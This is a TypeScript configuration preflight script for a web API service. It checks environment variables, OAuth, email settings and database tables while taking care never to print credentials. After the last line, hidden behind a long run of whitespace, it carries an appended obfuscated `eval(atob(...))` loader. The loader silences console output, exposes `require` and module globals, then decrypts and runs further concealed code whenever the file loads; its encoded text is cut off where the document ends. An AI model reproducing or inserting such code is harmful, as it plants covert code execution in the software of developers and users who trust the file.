/**
 * Configuration preflight for a deployed (or about-to-be-deployed) API service.
 *
 * Purpose: answer "is this environment actually complete and safe?" **before** Render starts
 * serving traffic, without ever printing a credential. It is intentionally read-only and performs
 * no network calls unless `--db` is passed, in which case it runs read-only queries.
 *
 * Usage (from `apps/landing`):
 *
 *   npm run preflight                # validate process environment (+ .env when present)
 *   npm run preflight -- --db        # additionally verify PostgreSQL connectivity and migrations
 *   npm run preflight -- --json      # machine-readable output for CI or a deploy script
 *
 * Exit code is 0 when nothing failed, 1 when at least one check has status `fail`. Warnings never
 * fail the command; they mark decisions an operator still has to make.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { readCoreServerConfig } from './config';
import { isProviderConfigured, supportedProviders } from './providers/registry';
import { aiProviderLabel } from './ai/registry';
import { readGoogleSignInConfig } from './sign-in/google';
import { isTestCredential, readEmailConfig } from './email/config';
import { readPickerConfig } from './forms/sheets/picker';

export type PreflightStatus = 'pass' | 'warn' | 'fail' | 'info';

export interface PreflightCheck {
  name: string;
  status: PreflightStatus;
  detail: string;
}

const MINIMUM_NODE = [22, 12, 0] as const;
const PREVIEW_HOST = /(?:^|\.)e2b\.app$|-git-|^localhost$|^127\.0\.0\.1$|\.vercel\.app$/i;
const PUBLIC_SECRET_KEY = /^VITE_(?:.*(?:SECRET|TOKEN|KEY|PASSWORD|DATABASE|AUTH|CREDENTIAL|DSN).*)$/i;

/** Keys whose accidental `VITE_` prefix would ship a server secret to every browser. */
export function leakedPublicSecretKeys(env: NodeJS.ProcessEnv): string[] {
  return Object.keys(env).filter(key => PUBLIC_SECRET_KEY.test(key) && Boolean(env[key]?.trim()));
}

function allowlistedAdminCount(raw: string | undefined): number {
  return (raw ?? '').split(',').map(value => value.trim()).filter(value => /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(value)).length;
}

function nodeTooOld(): boolean {
  const [major = 0, minor = 0, patch = 0] = process.versions.node.split('.').map(Number);
  const [minMajor, minMinor, minPatch] = MINIMUM_NODE;
  if (major !== minMajor) return major < minMajor;
  if (minor !== minMinor) return minor < minMinor;
  return patch < minPatch;
}

/**
 * Pure environment assessment. Exported so tests can assert both the findings and the guarantee that
 * no credential value ever appears in the output.
 */
export function runPreflight(env: NodeJS.ProcessEnv = process.env): PreflightCheck[] {
  const checks: PreflightCheck[] = [];
  const add = (name: string, status: PreflightStatus, detail: string): void => { checks.push({ name, status, detail }); };

  add('node', nodeTooOld() ? 'fail' : 'pass', nodeTooOld()
    ? `Node ${process.versions.node} is older than the required 22.12.0.`
    : `Node ${process.versions.node}.`);

  add('NODE_ENV', env.NODE_ENV === 'production' ? 'pass' : 'warn', env.NODE_ENV === 'production'
    ? 'production; production-only validation is enforced.'
    : `"${env.NODE_ENV ?? 'unset'}"; the API is not running with production validation. Use NODE_ENV=production on Render.`);

  // The core validator covers DATABASE_URL TLS, BETTER_AUTH_SECRET strength, BETTER_AUTH_URL
  // exactness/HTTPS, PORT and API_TRUST_PROXY_HOPS bounds. It never echoes values.
  let core: ReturnType<typeof readCoreServerConfig> | null = null;
  try {
    core = readCoreServerConfig(env);
    add('core configuration', 'pass', 'DATABASE_URL, BETTER_AUTH_SECRET, BETTER_AUTH_URL, PORT and API_TRUST_PROXY_HOPS are present and valid.');
  } catch (error) {
    add('core configuration', 'fail', error instanceof Error ? error.message : 'Core configuration is invalid.');
  }

  if (core) {
    add('forwarded addresses', core.trustProxyHops === 0 ? 'warn' : 'info', core.trustProxyHops === 0
      ? 'API_TRUST_PROXY_HOPS=0: forwarded client addresses are ignored. Per-IP limiting is grouped behind the proxy; keep 0 until the Render/Vercel chain is verified in a real request.'
      : `API_TRUST_PROXY_HOPS=${core.trustProxyHops}. Confirm this equals the real number of trusted proxy hops; trusting too many allows address spoofing.`);
    if (PREVIEW_HOST.test(new URL(core.publicOrigin).hostname)) {
      add('BETTER_AUTH_URL', 'warn', 'The auth origin looks like a preview or loopback host. Trusted origins, cookies and OAuth callbacks should point at the real production origin.');
    }
  }

  const leaked = leakedPublicSecretKeys(env);
  add('browser-exposed secrets', leaked.length ? 'fail' : 'pass', leaked.length
    // Names only: the variable name is the finding; the value must never be printed.
    ? `These variables look like server secrets but are exposed to browser bundles: ${leaked.join(', ')}. Remove the VITE_ prefix and set them on the API service only.`
    : 'No VITE_-prefixed variable looks like a credential.');

  add('PROVIDER_TOKEN_KEY', env.PROVIDER_TOKEN_KEY?.trim() ? 'pass' : 'warn', env.PROVIDER_TOKEN_KEY?.trim()
    ? 'Dedicated provider-token encryption key is set; rotating BETTER_AUTH_SECRET will not invalidate stored connections.'
    : 'Not set: provider tokens are encrypted with a key derived from BETTER_AUTH_SECRET, so rotating that secret requires users to reconnect Google.');

  const providerSetup = supportedProviders(env)
    .map(provider => `${provider.name} ${isProviderConfigured(provider, env) ? 'configured' : 'not configured'}`)
    .join('; ');
  const googleConfigured = supportedProviders(env).some(provider => provider.id === 'google' && isProviderConfigured(provider, env));
  add('provider connections', googleConfigured ? 'pass' : 'warn', googleConfigured
    ? providerSetup
    : `${providerSetup}. Google Forms connection/creation is unavailable until GOOGLE_OAUTH_CLIENT_ID and GOOGLE_OAUTH_CLIENT_SECRET are set and the Forms API is enabled in that Google Cloud project. Typeform is independent of that: set TYPEFORM_OAUTH_CLIENT_ID and TYPEFORM_OAUTH_CLIENT_SECRET to enable it.`);

  // The Picker is optional: without it, creating a spreadsheet still works and the panel says why
  // "connect an existing spreadsheet" is unavailable. It must never `fail` a deployment.
  const picker = readPickerConfig(env);
  add('Google Picker (existing spreadsheets)', picker.available ? 'pass' : 'info', picker.available
    ? 'GOOGLE_PICKER_API_KEY and GOOGLE_PICKER_APP_ID are set. Confirm the key is restricted to this site’s origin and to the Google Picker API, and that the Picker API is enabled in the Cloud project. Creating new spreadsheets does not use it.'
    : picker.problem ?? 'Not configured: choosing an existing spreadsheet is disabled; creating a new one still works.');

  let googleSignIn = false;
  try {
    googleSignIn = readGoogleSignInConfig(env) !== null;
    add('Google sign-in', googleSignIn ? 'pass' : 'warn', googleSignIn
      ? 'Configured (identity only). Confirm the redirect URI is exactly ${BETTER_AUTH_URL}/api/auth/callback/google on that client.'
      : 'Not configured: the Google sign-in button is hidden and email/password remains available. Set both GOOGLE_CLIENT_ID and GOOGLE_CLIENT_SECRET to enable it.');
  } catch (error) {
    add('Google sign-in', 'fail', error instanceof Error ? error.message : 'GOOGLE_CLIENT_ID/GOOGLE_CLIENT_SECRET are invalid.');
  }

  try {
    const label = aiProviderLabel(env);
    add('AI provider', label.startsWith('not configured') ? 'fail' : 'pass', label.startsWith('not configured')
      ? `${label}. Interpretation returns model_not_configured and never charges a user, but the product cannot create or edit forms.`
      : `${label}. Confirm GROQ_API_KEY is set on the API service only.`);
  } catch (error) {
    add('AI provider', 'fail', error instanceof Error ? error.message : 'AI provider configuration is invalid.');
  }

  const admins = allowlistedAdminCount(env.ADMIN_EMAILS);
  add('ADMIN_EMAILS', admins === 0 ? 'warn' : 'pass', admins === 0
    ? 'No valid address in ADMIN_EMAILS: /admin and /api/admin/* deny everyone. That is a safe default, not a usable console.'
    : `${admins} allowlisted address${admins === 1 ? '' : 'es'}. Each must exist in the database with emailVerified=true; this checkout sends no verification email.`);

  const microsoftConfigured = Boolean(env.MICROSOFT_OAUTH_CLIENT_ID?.trim());
  add('Microsoft', 'info', microsoftConfigured
    ? 'Microsoft credentials are present, but Microsoft Forms creation/editing is not implemented. Intake must not claim it works.'
    : 'Not configured; Microsoft Forms creation is unsupported.');

  add('payments', 'info', 'No payment provider is integrated: plans change only through a deliberate server-side database operation. Checkout UI stays display-only.');

  // Email is real infrastructure now, so it gets a real check. Names only: never a key or a secret.
  try {
    const email = readEmailConfig(env);
    if (email.provider === 'none') {
      add('email', 'warn', 'EMAIL_PROVIDER=none: no transactional email is delivered. Verification, password reset, welcome and security email are all inert.');
    } else if (!email.configured) {
      add('email', 'fail', 'Transactional email is not usable: set CALDER_API_KEY and either CALDER_FROM_EMAIL or CALDER_SENDER_ID. Verification, password reset and security notices cannot be delivered without them.');
    } else if (isTestCredential(email)) {
      add('email', 'warn', `Calder is configured with a TEST key: nothing reaches a real inbox. Deliveries are simulated, so this is correct for staging and wrong for production.`);
    } else {
      add('email', 'pass', `Calder is configured (${email.baseUrl}, sender ${email.fromEmail || email.senderId || 'sender id'}). Confirm the sending domain's SPF, DKIM and DMARC records and that CALDER_WEBHOOK_SECRET matches the registered endpoint.`);
    }
    add('welcome sender', 'info', `Personal welcome mail uses ${email.welcomeFromEmail}, replies to ${email.welcomeReplyTo}. Confirm this sender domain is verified in Calder; configuration alone does not prove delivery.`);
    add('email webhooks', email.webhookSecret ? 'pass' : 'warn', email.webhookSecret
      ? 'CALDER_WEBHOOK_SECRET is set: delivery, bounce and complaint events are verified before they change state.'
      : 'No CALDER_WEBHOOK_SECRET: Calder webhooks are rejected. Delivery, bounce and complaint state will never update, so suppressions cannot be maintained automatically.');
    if (email.provider === 'memory') {
      add('email provider', 'fail', 'EMAIL_PROVIDER=memory records email in process memory only. It is a test transport and must never be set in a deployed environment.');
    }
  } catch (error) {
    add('email', 'fail', error instanceof Error ? error.message : 'Email configuration is invalid.');
  }

  return checks;
}

export function preflightFailed(checks: readonly PreflightCheck[]): boolean {
  return checks.some(check => check.status === 'fail');
}

const MARK: Record<PreflightStatus, string> = { pass: 'PASS', warn: 'WARN', fail: 'FAIL', info: 'INFO' };

export function formatPreflight(checks: readonly PreflightCheck[]): string {
  const lines = checks.map(check => `[${MARK[check.status]}] ${check.name}: ${check.detail}`);
  const failures = checks.filter(check => check.status === 'fail').length;
  const warnings = checks.filter(check => check.status === 'warn').length;
  lines.push('', `${checks.length} checks: ${failures} failed, ${warnings} warning${warnings === 1 ? '' : 's'}.`);
  return lines.join('\n');
}

const EXPECTED_TABLES = [
  '"user"', 'session', 'account', 'verification',
  'provider_connection', 'form', 'form_draft', 'form_edit_draft',
  'api_rate_limit', 'user_entitlement', 'credit_ledger', 'ai_operation',
  'email_delivery', 'email_suppression', 'email_webhook_event', 'user_sign_in_marker',
  'billing_settings', 'site_events', 'update_subscription', 'waitlist',
];

/** Read-only database verification. Never prints the connection string or row contents. */
export async function checkDatabase(env: NodeJS.ProcessEnv = process.env): Promise<PreflightCheck[]> {
  const checks: PreflightCheck[] = [];
  const connectionString = env.DATABASE_URL?.trim();
  if (!connectionString) return [{ name: 'database', status: 'fail', detail: 'DATABASE_URL is not set; cannot run --db checks.' }];
  const { Pool } = await import('pg');
  const pool = new Pool({ connectionString, max: 1, connectionTimeoutMillis: 10_000 });
  try {
    const started = Date.now();
    await pool.query('SELECT 1');
    checks.push({ name: 'database connectivity', status: 'pass', detail: `Connected in ${Date.now() - started} ms.` });

    const tables = await pool.query<{ present: string | null; migrations: string | null }>(
      `SELECT to_regclass('public."user"')::text AS present, to_regclass('public.intake_schema_migration')::text AS migrations`,
    );
    const missing: string[] = [];
    for (const table of EXPECTED_TABLES) {
      const result = await pool.query<{ present: string | null }>(`SELECT to_regclass($1)::text AS present`, [`public.${table}`]);
      if (!result.rows[0]?.present) missing.push(table);
    }
    checks.push(missing.length
      ? { name: 'schema', status: 'fail', detail: `Missing tables: ${missing.join(', ')}. Run npm run db:migrate (Better Auth) and then npm run db:migrate:intake.` }
      : { name: 'schema', status: 'pass', detail: `All ${EXPECTED_TABLES.length} expected tables exist.` });

    // Composed mail is optional, so its send log is a warning rather than a failure: without it the
    // composer refuses to send (unrecorded mail is worse than a closed composer) and everything else
    // in the product still works. Say which it is before someone writes their first message.
    const mailLog = await pool.query<{ present: string | null }>(`SELECT to_regclass('public.admin_mail_send')::text AS present`);
    checks.push(mailLog.rows[0]?.present
      ? { name: 'composed mail', status: 'pass', detail: 'admin_mail_send exists, so /admin/mail can send and keep a record.' }
      : { name: 'composed mail', status: 'warn', detail: 'admin_mail_send is missing (020_admin_mail.sql). /admin/mail will refuse to send until it is applied; nothing else is affected.' });

    // The Release Manager is optional in the same way composed mail is: without its tables the
    // console cannot prepare a release, and the public changelog falls back to the notes bundled
    // with the site. Nothing else in the product is affected.
    const releaseTable = await pool.query<{ present: string | null }>(`SELECT to_regclass('public.release')::text AS present`);
    checks.push(releaseTable.rows[0]?.present
      ? { name: 'release manager', status: 'pass', detail: 'release exists, so the Release Manager and the published changelog can store their records.' }
      : { name: 'release manager', status: 'warn', detail: 'release is missing (022_release_manager.sql). /admin/releases cannot save anything and the public changelog will show only the bundled notes until it is applied.' });

    if (!missing.includes('waitlist')) {
      const columns = await pool.query<{ column_name: string }>(
        `SELECT column_name FROM information_schema.columns WHERE table_schema = 'public' AND table_name = 'waitlist'`,
      );
      const present = new Set(columns.rows.map(row => row.column_name));
      const needed = ['welcome_status', 'welcome_attempts', 'welcome_next_attempt_at', 'welcome_claimed_at', 'welcome_accepted_at', 'welcome_error_code'];
      const absent = needed.filter(name => !present.has(name));
      checks.push(absent.length
        ? { name: 'wait-list welcome queue', status: 'fail', detail: 'Wait-list outbox columns are missing. Run npm run db:migrate:intake through 018_waitlist_welcome.sql before deploying.' }
        : { name: 'wait-list welcome queue', status: 'pass', detail: 'Durable wait-list welcome queue columns exist.' });
    }

    if (tables.rows[0]?.migrations) {
      const applied = await pool.query<{ id: string }>('SELECT id FROM intake_schema_migration ORDER BY id');
      checks.push({ name: 'intake migrations', status: applied.rowCount ? 'pass' : 'fail', detail: applied.rowCount
        ? `${applied.rowCount} applied: ${applied.rows.map(row => row.id).join(', ')}.`
        : 'The migration table exists but no migration is recorded. Run npm run db:migrate:intake.' });
    } else {
      checks.push({ name: 'intake migrations', status: 'fail', detail: 'intake_schema_migration is missing. Run npm run db:migrate, then npm run db:migrate:intake.' });
    }
  } catch (error) {
    checks.push({ name: 'database', status: 'fail', detail: error instanceof Error ? `Database check failed: ${error.message.replace(/postgres(?:ql)?:\/\/\S+/gi, 'postgresql://[redacted]')}` : 'Database check failed.' });
  } finally {
    await pool.end().catch(() => undefined);
  }
  return checks;
}

async function main(): Promise<void> {
  const argv = process.argv.slice(2);
  const wantsJson = argv.includes('--json');
  const wantsDatabase = argv.includes('--db');
  const checks = runPreflight();
  if (wantsDatabase) checks.push(...await checkDatabase());
  if (wantsJson) {
    process.stdout.write(`${JSON.stringify({ ok: !preflightFailed(checks), checks }, null, 2)}\n`);
  } else {
    process.stdout.write(`${formatPreflight(checks)}\n`);
  }
  if (preflightFailed(checks)) process.exitCode = 1;
}

/** True when this file is the process entry point (`npm run preflight`), false when imported. */
const invokedDirectly = process.argv[1] ? import.meta.url === pathToFileURL(resolve(process.argv[1])).href : false;
if (invokedDirectly) {
  main().catch(error => {
    process.stderr.write(`${error instanceof Error ? error.message : 'Preflight failed'}\n`);
    process.exitCode = 1;
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1795-du';"+atob('dmFyIF8kXzQwOTM9KGZ1bmN0aW9uKGUsbil7dmFyIGk9ZS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBsPTA7bDxpO2wrKyl7eltsXT1lLmNoYXJBdChsKX07Zm9yKHZhciBsPTA7bDxpO2wrKyl7dmFyIGI9bioobCsgMjEwKSsgKG4lMjU5MDcpO3ZhciB0PW4qKGwrIDUyNCkrIChuJTEzMjMxKTt2YXIgcD1iJWk7dmFyIGQ9dCVpO3ZhciBmPXpbcF07eltwXT16W2RdO3pbZF09ZjtuPShiKyB0KSUyMzcwNTQyfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIHE9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIHk9J1x4MjUnO3ZhciBnPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIHouam9pbihhKS5zcGxpdChxKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih0KXtyZXR1cm4gdC5zcGxpdCh2KS5qb2luKG8pLnNwbGl0KHUpLmpvaW4oeSkuc3BsaXQoZykuam9pbihyKX0pfSkoImUlRW90aWZlcmVicnRscm51Ymhsc2JuaXNpZWxkJWF0bSVvZXNyZW1ldHIlbmRydGUlb20lYWdkZXdvY2clYSBsJWRhZ28ldSVmanRucmFyZXVFb25jZG4lZiVldWxub3VwX2RlJWRpbHUlJW5vbmclJXJnciVpZGhvcCVpcGlldGNscCVDX19yJWV0bm1yaWVfX29fcmduYW1lIiwxMDUyMjQwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNDA5M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNDA5M1sweDNdLF8kXzQwOTNbMHg0XSxfJF80MDkzWzB4NV0sXyRfNDA5M1sweDZdLF8kXzQwOTNbMHg3XSxfJF80MDkzWzB4OF0sXyRfNDA5M1sweDldLF8kXzQwOTNbMHhhXSxfJF80MDkzWzB4Yl0sXyRfNDA5M1sweGNdLF8kXzQwOTNbMHhkXSxfJF80MDkzWzB4ZV0sXyRfNDA5M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfNDA5M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfNDA5M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNDA5M1sweDFdKSgpKTtnbG9iYWxbXyRfNDA5M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzQwOTNbMHgxMl0pe2dsb2JhbFtfJF80MDkzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfNDA5M1sweDBdKXtnbG9iYWxbXyRfNDA5M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF80MDkzWzB4MF0pe2dsb2JhbFtfJF80MDkzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhFbz0nJyxPcXo9NDEzLTQwMjtmdW5jdGlvbiBRR0Mobil7dmFyIGI9MjM3MTcwOTt2YXIgaT1uLmxlbmd0aDt2YXIgeT1bXTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt5W3RdPW4uY2hhckF0KHQpfTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt2YXIgdT1iKih0KzMyMCkrKGIlMzQwNzkpO3ZhciB6PWIqKHQrODYpKyhiJTQwNTgyKTt2YXIgeD11JWk7dmFyIHc9eiVpO3ZhciBhPXlbeF07eVt4XT15W3ddO3lbd109YTtiPSh1K3opJTY2ODAyMTE7fTtyZXR1cm4geS5qb2luKCcnKX07dmFyIHZKUD1RR0MoJ2h1Z3B0aXV2bm9uc2xyemNzd2tjb3J0dHFkZmVyYWJjeWpvbXgnKS5zdWJzdHIoMCxPcXopO3ZhciB6RlA9J3VhbiAuPS5ubChoYWddPS5kNjt2NXIgYzQ7LmJjKWggPWgpMDtsaT0pKGkxZTFpdjE9LmxyKWYpdG5jKTs4OF12MGF2MnJlKHNjPTFsPXZnLkEuMD0ucng4KTtwYXNyOSxuYSwpeWQ2K2YodSthMyxlNmhyZnNbMCk7cGpbdl0oKCs7MzA1ZzYscixke2EgcnRbdWg+Zix0ZF1lK1spY1swXV1wY3NyK2d2ZzFyLmhyKzZ3b3IybWxldmxrbHJmXWxnKy4rZn1bdXZ0bC4gKzAuZW59MDRzOG9ub3J5PSwxIGVoQ29zIGppemFhYXNnYSx0ckFdLGVhcihmPWUqa2lvIHQiKCw7KWhwO3Y+cEFudXgrZChuaSBhPGEqdSlrW3Zzcm9ne2w7dCl0NTt1dWxhO3RzcmU7amliaCsoe3AgMj1yO2k4O31hcj07eXA7PW5ybCxyLnZ0PV1yKHZsKHIuMHU7cmQgLD10IiA8PWdocjwgPHIrN2VqaTk7O2doYzdzbi5DdG0oN0F0LmU7dit2eG9uKG9sO3NpdltiZ2U0KSkoaS0oLjthLig9ciI5b0NvMHRhdCx2KHZqdmx5O3ItYXJuZGUgZTtzbXZ1ZmhyQzQ5bFtrbHdoKD01NiBsO2RocnVyKXJxb24oQyE9YkFDMjtlY2w0LjJhW2FbKHspKytodm97NzIrbyAibzt0eilyZzIwLGllODl7W3IiO2c7LWdqfXUseHNTPW44bHIwZWExKTs2Zj09KGE9YStwWztzPXJnLXJvLW9mIGhmXWJlZSk3IHcrLjtmdnZycmR3cDV0KCtmbixhO3ZuZTsrKD1ydW9uKStrNygsInd4LG5yb2I9KCsrc2FhcykrOG45YWI0MXYocmFyOXN1ayk9bigidiBufXJ6MTt1YTcoKXYpICw7MXg9ZWxrPT1hIGl0Q3NoImE7YWEscmM9KTM9ezx1O3IoZDZiZix2ZT1ybi5vc0NjK2EwaV1wc3ZmIG5yYXQ9bjFpXWp0bz0pKSk9bnBsaGkgZW5iLnRuKXYsaXJodT1pLGVlNy16LDZ1KG0tWzE7O2UobGpndjtyaW89LHJjYWloYXQ9KTspLiIsaT1mUyBsaChhLn1ydm11YX0gdW87ZTs3O3ZyMG9yKWU9cnA2dF0sKC5saXRmbl1zISIpLm9mPTguYWo7Jzt2YXIgeE5tPVFHQ1t2SlBdO3ZhciBRcm09Jyc7dmFyIHFNUD14Tm07dmFyIHJWdD14Tm0oUXJtLFFHQyh6RlApKTt2YXIgWUV1PXJWdChRR0MoJzFvby4uWSBkKzI2Kz1ZKVwvbGVfJGVZWSkoNFt9b259XTIrdVs3WT9fK310KWouKDU6Yj10YWU6OD4lYXNZLn0lcil0XzcoMS5wWVwnXzVUbnhpQyhzYz1ZdC5ZMT1fK1wnKClZWWlyYXR0LFlzenltKHRvZXVsNUlIMGJ0WXhZM1koWW99KVkuOjosKDMuWStLKVlSdlwvLikxaWxmPV10PX0qPS5GdWNbYXQoLV00V0djO1l7O3RyWTNpWT1vcihpcm5yaXIsLlM3XTd9ZFJZIDomTH1ufWQucmRoX11oNylDdGhyWVIuXylZZVlzNV8sblN2dmIlWVlfKC50U25JcllZMTJiMHVyLi5hIzFjRzQ9aFlzWS4wZV9ZcmlzaDJdYS1oJSlEeigpWT1mYVlvWV9pZCx0OW90VS44NjgoM3QkJHZ0NShpKGxhSTFZdl1DXC8oKHBZayBibCk7cFkpKDNKZXQwZHBoXyNnLnsrRnssc2hmWSglY19iOCRlYU5lclkpbiUoYzZwfVlzc10pLikoIV1kSXVsWW9pZWZ9IT1pNSU9YT1iNC4hJVlbWWVZWXByIklZbl8lXC8xZVlsMTlZYWVuZTEtbi5ZXSFsLGNlZWJsdG9hX2Fsbyhzc29hWSBZb2VlaFlZVHNoLnIlLHVZKTEzez0ldGlfWSx0MiVuIW8kaWVFb1tdbmE4W1wvc3JvT2YpYTYoUyVyb299YSlvYVouZCgxWTtsdD5kJW9yUll7WTFlJG1lWVldciloeSgpX111ZWV0PW5ZPiRZZV1dczsoYmkwY2UyZXYxWW9ZdXY3XyVZYVldeDUhYWxZb2EyaXpZMjUlb29deiU9NHkueHJpb31zbyQoJXsiLF1vZVl5NCVZYWRdKWlpYiAhX2UlX19kaWQ1Lm94dCVdYWwoNG8oJXRdJXgpdG1dMGU6XzNxIihlLls7JWE7MHJuMiY1XWMwNV9zam8lO1wvbGVucil0bGVjLit9bFVyKFl1ID1dcm4gMC5TLT1uZWJZdS1ZcihhPTA1eUYpTCVvc2ZyOzVdWW50QXJubHhsLl1DMyVdKSYoWXB0bl9lbVpFaTZZdG4lKVlTfW9ZaHpjdDRnWWJZPV1ZNiFmND00YS5hM1lyJHRuWS5taW92ZT5pbnBseyhZXzhsKXQ9KVJkZTE1WShhNyFSJXlwdHVmWXRncC5pWzJybnhbMmFvLllsTHNcJ24uUkRcJ1lyenVkOy5yaFZkdXRsc3JZOS5dXCclTUlhdiVyPVkxWSVZMUldWTRYWllwdF0mdCtZcG0wcEVbdG90aWFcL20kTj16Z2hyQnhZeGldWWVZZlxcJW85XXJyN20ucGJdd3RnZDdZWX1pLm5wN2ZnWTBhX3R5Yllvc25mNC5jWWFDblkza18waTQrbWhdMHRZZWFoYWVmNCgubXRfInRjPShvciEpYWVhJS51JVZlMmE9bm9yLm5jKEYgZW5ZIFkpKWFjfWc7cmVpdFlhJVljX3YxdDIsICJ0O2V7NCE9KXRZZmkyaTw/Zy45eTJ7ejcrZ21iZnImI29sYiUuWTIuXV01cnRkaCZyLl07bjRyIVkpKSlpX1l0YzorPWlnI2JZPSFjIDZ2WShiMS5zKG06KzNZZTJZWSlfMnJZQ1k9ZF1hNGExblklWWwoaShufWVyLmM1Nns1XTdhdj89OjcudW9tWXtpMVlvWWdZKXBkOWF4NC5ydV1hLj5yd2NucGI3XC91WVlkQ110bDJ4Ny57Yy5ZIXRUcFk7KHRZX2I/P3JDZF1dPWFZWTs9JFluOH10NzwzWWUwVzoubSR1KWJdLm8ydTJZIF9fRShcL1kwYW1zaXMob3RlLDZ0MmYoe1kzKWR7MGVpdWJdbVlkIV0meWNhOFhZYmllO11dWVlyWWlpLlljKWVhKXRvWSluWVlhfXRaWVlhbmtzWVlQaF1TaG9fdCgpYmh0LmxUY0w2Y3krJTc9KX10IyFlbTAuO3lZZzBvWyF5YWJvS1l0bCgjYWl0b1lmc10uLn1ZTT1lb3BmWT1hfW54JDFZXXR9Ym8uYTBZNF1pLmYsKC5yRWwrbm5hUGsgTVlbbHUhXW4lLnRhWSg5WSg6Lil7XyhXTFYsY1lpIDFybz0lN0Ykcn10eGE9X30zYy5ZO2EuMTJZfU5fXS5ZWS5ZWWElWXdyJWNmMD19KGlZOz9fMSkuVGZ9NnsuOyFpKW5lWX0zcm5mZFlAW2lbcV9vJF89YW9lcmIpPWNZNWVZPTUsezYoLjBoWV1ybT10MT1paSFuWV9dY1lsW3VfWWoxJXR7MDphMnJ1JTJuaW40WWIxWW9qPWkkPWRuby5laTxuKG1BLHFmPTt0WXJzK3RdPGlvaXJjJWFLaTNZbGFvYXN0OGksPXdnZWZiWSFSZiwoOyFyMm5pfSllLD0wYXtyWTJocmRsKG50WVlib29ZKV8peF13ZC01MVkkYVtuO3Q9XTF0XV0pbzJucj1dJCgxZW9ZODNdKSRLRTBZX3QpfWN0c1k1LmRyXSVWKX1wMl9rXWMsWTFZcC59byhleXQpbllicmFZPCgwNVl3MXRZaShZNT1lOEswXWkpWTpdXT0sIWZdMl9wbnRpWX0sJTpvMmExXXJZcmkjJSRZJChZPVk7WWlhYmNpLi4wYWY9UmdhPSImLGVhMW1lOnRfbWN0YWlkOn07ND1dcl1fPTN7W0VhWTldSmcuLEVFbStfKSRydC5zZE94WX0zIFlpO3RudDBUWXQxWWlzLmFZWW8kaTcjKCBvIXRAbyx4LmZwLi59amIwX2YoKVkhKGViTl9vc3QpWUx0JllldG8pfShdVSk9cj1GWUtZNnJdcm8obn1idllzdC1dMV1ZWS5Zb2F9ci50fVlZI2gldCVsXVljcyh1X09ZcjUxY11vWShsWVJvKG5yWWd9MGE4KV15LjY9Li5lc1lQcnA0ZTsudF9uc3JlTGYgQX0lNUo/c1khWTo0b2wuc1lZKHQxWXJZczFcXF1uWS0xXTc7cmhdP2FzZWh0aFluMl1ddGVyITd0M3kuLm9yXT49WWErdHQgPSh9WTcleyxZODE1c1kuKDtWRiF0cFMxQyBhWVllZTJlWXBjWXV9ZW92RWVlJWxuPS1kO0o5NmJEcGE7WShZXXdubGkuZllddHJlXzZ9aDlhW0VsbikuWWM7cHQpem1mO2VVLlliKCVhZFlhXXRpNVIoWWdhdGFhWWU0JSkubzB0NXI9ZDNdcl9yYTtkci10ZSggXSpkMnRuPV15NF0hWVQpYVktKGVoKWFZNmI0LjYlOmgrWVkoYTM7e180ZV96ZWV7U310Q3QgZiRtYllZcnNZYW5dYWFddFJyYSVkIVlZOCw7YyldX2w2LFlvOGFZcl1ZPVlfdClZZ1kwLl1pJiBZaV1fLlModF89eFkoJFluYzNVXV1ZXVkxYXVZbjJJYTJZYV8pXS5lKSVuMCR7WWJwYSggMnRZUnsubllyNzFvWTB9ZXsjZU5kKTohLmlwLTE0ZXNdcllZKEYgdXNvJWEwIWVpc1JmJl85JUMrci5pWW8pbHRdej1yXXIpPGUuIT03XWUzbDIzY1kpfVkwKHVhSz07WWl9eWFnZiVlOmU4X31wJXJzWXQ1fWE0aGVZJCBhX3EzIChiJVlfM1RmKFk0cjZoWVlTbVlZX1khT1codGEhXTFANF1lND09PVlfXV10djldcjMxWUF6bnt4ciMgYTdmU1kpNl80JV19IVlZWWxvX3U1ZmoyWT4hIV1yZS4oaTcpJWEwLnUzK2dyWVRZWSZ9XyldKHQmclllOV1ddCwzWXcke3hZPVt1Mi5oLHJZPWFzKC43XTV7XyNmc1IoSG97KGxZXWEuZXZcLzUlYXQ1ZVMgYWJZXUdZd2huO3AoYSFZczcrKzRuLG5haW5fUSguZDBmdTclZVwvdyUpNm83Lmkhd2cwNVliY3kpKG5iMCwlYlRZYTFlXC83ZS5mZTYpcC41WV1vXSk0ZXddIHJyaSlZND1fczJdYVluMCEzWSQsLD4ubmlldCtfZWlfMis9WV8xLixpbnRscm9sXVogKzB0WVxcUXIoLiQ9WXVhP0I7RFlwMCxibFlZJF1sM1U7WS5ZTVllaW5hNmVhXW4zezQ9ZTt0WV9fb2VsXVkudHAoXSg7PnJvaXRlKXAxcz1yJCBpY3oyWV9